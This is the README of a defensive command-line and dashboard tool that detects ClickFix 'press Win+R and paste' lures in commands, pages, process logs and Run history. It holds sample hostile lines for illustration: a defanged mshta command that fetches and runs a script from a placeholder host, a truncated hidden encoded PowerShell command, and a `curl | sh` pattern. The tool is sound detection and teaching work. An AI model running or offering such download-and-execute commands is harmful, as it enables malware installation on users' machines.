# clickfix-detector

![tests](https://github.com/mirmueezakhtar/clickfix-detector/actions/workflows/tests.yml/badge.svg)

Finds ClickFix attacks in copied commands, web pages, Windows process logs and the history of the Run window.

![The dashboard of clickfix-detector](docs/demo.gif)

**What is ClickFix?** A web page says "verify you are human" and tells you to press `Win + R`, `Ctrl + V` and `Enter`. The page has already put a command into your clipboard, so you run the malware yourself. There is no exploit and no attachment, which is why many filters miss it. Microsoft counted it as the way in for 47% of the cases its experts handled in 2025 ([Hacker News](https://thehackernews.com/2026/09/17000-urls-reveal-how-clickfix-turns.html)).

```
$ clickfix-detector logs examples/sysmon.jsonl
MALICIOUS  100/100  examples/sysmon.jsonl:3  mshta hxxps[:]//lure.example/v.mp4 # I am not a robot - reCAPTCHA ID 4471
  +70  mshta runs a script from the web  [T1218.005]
  +40  a comment pretends to be a human check, so that the user sees this and not the command  [T1204.004]
  +20  started by explorer.exe, like something that was typed into the Run window  [T1204.004]
  address: hxxps[:]//lure.example/v.mp4
```

Nothing is ever run or downloaded. Addresses are printed as `hxxps` so that nobody clicks them by accident.

## Features

- Checks four things: a pasted command, a web page, process logs and the history of the Windows Run window
- Decodes hidden text first (Base64, hex, joined strings), layer by layer
- Gives points for every risky step and says why, with the MITRE ATT&CK number
- Lists the addresses for your block list, written so that nobody can click them
- Works in the browser, in the terminal and as JSON for scripts

**Who is it for?** Help desks, SOC teams and students who want to see how this trick works.

## Install

```bash
pip install git+https://github.com/mirmueezakhtar/clickfix-detector
```

Every [release](https://github.com/mirmueezakhtar/clickfix-detector/releases) also has the whole program as one file. Start it with `python clickfix-detector.pyz`. It needs Python 3.10 or newer and no other libraries.

## Dashboard

```bash
clickfix-detector ui
```

It checks a pasted command, a saved web page, process logs or the history of the Run window. `Show an example` loads a harmless sample in each tab.

The page runs on your computer, and only your computer can open it.

## Screenshots

### Command

The input looks like a terminal, but nothing is run. On the left you see what is hidden inside of the command, on the right why it is dangerous.

![Command](docs/screen-command.png)

### Web page

Paste the source code of a page or choose a saved file. The tool finds scripts that fill the clipboard and texts like "press Win + R".

![Web page](docs/screen-page.png)

### Process logs

Finds out who has already run such a command. Each hit shows the computer, the command and the reasons.

![Process logs](docs/screen-logs.png)

### Run history

Windows remembers what was typed into the Run window. This checks one computer in a minute.

![Run history](docs/screen-runmru.png)

### Dark colors and phone

<img src="docs/dark.png" width="640" alt="Dark colors"> <img src="docs/phone.png" width="190" alt="On a phone">

## Use

```bash
clickfix-detector command 'powershell -w h -enc aQBlAHgA...'     # what a page told you to paste
clickfix-detector page saved-page.html
clickfix-detector logs sysmon.jsonl                               # Sysmon event 1, Windows 4688 or Elastic, one JSON per line
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU | clickfix-detector runmru
```

`--json` before the subcommand gives the result for scripts. The exit code is 1 if something was found, 2 for errors.

On a computer that may be infected, `runmru` is a good first look: Windows remembers what was typed into the Run window.

## How it works

```mermaid
flowchart LR
  A[Command, page or log] --> B[Decode hidden layers]
  B --> C[Check each layer with the rules]
  C --> D[Add up the points]
  D --> E{Score}
  E -->|70 and more| F[Malicious]
  E -->|35 to 69| G[Suspicious]
  E -->|below 35| H[Clean]
```

1. **Take off the disguise.** `p^o^w^e^r^s^h^e^l^l`, `` i`e`x ``, `'ht'+'tps'`, invisible letters, base64 (also reversed and UTF-16), lists of numbers. What was hidden is checked again, up to four layers deep.
2. **Look for signals.** 20 patterns for running code from the web through PowerShell, mshta, rundll32, msiexec, finger, bash and others, each with points and a MITRE ATT&CK number. A comment like `# I am not a robot` gives points too.
3. **Look at the surroundings.** In logs: was it started by `explorer.exe` or a browser? On pages: is there a step like "press Win + R", and does the page write to the clipboard?

From 35 points the result is *suspicious*, from 70 *malicious*.

## Limitations

- The points are set by hand. The tests have 12 attack shapes from public reports and 13 daily commands, which shows that the rules work, not how often they are wrong in your network.
- `curl ... | sh` is suspicious and not malicious, because many real tools are installed like this. A fake install guide for a well known tool ("InstallFix") looks the same as the real one, so check the address.
- Pages that load the command later from another server do not have it in the source. Then only the steps and the clipboard are seen.
- New Windows programs for running code are found by attackers all the time. Add them to `RULES` in `command.py`.

## Protect a computer

Block the Run window with a group policy where people do not need it, and teach one sentence: **no real website ever asks you to press Win + R.**

## Tests

```bash
pip install -e ".[dev]"
pytest
```

## License

MIT. The font of the dashboard is [Archivo](https://github.com/Omnibus-Type/Archivo), under the SIL Open Font License.
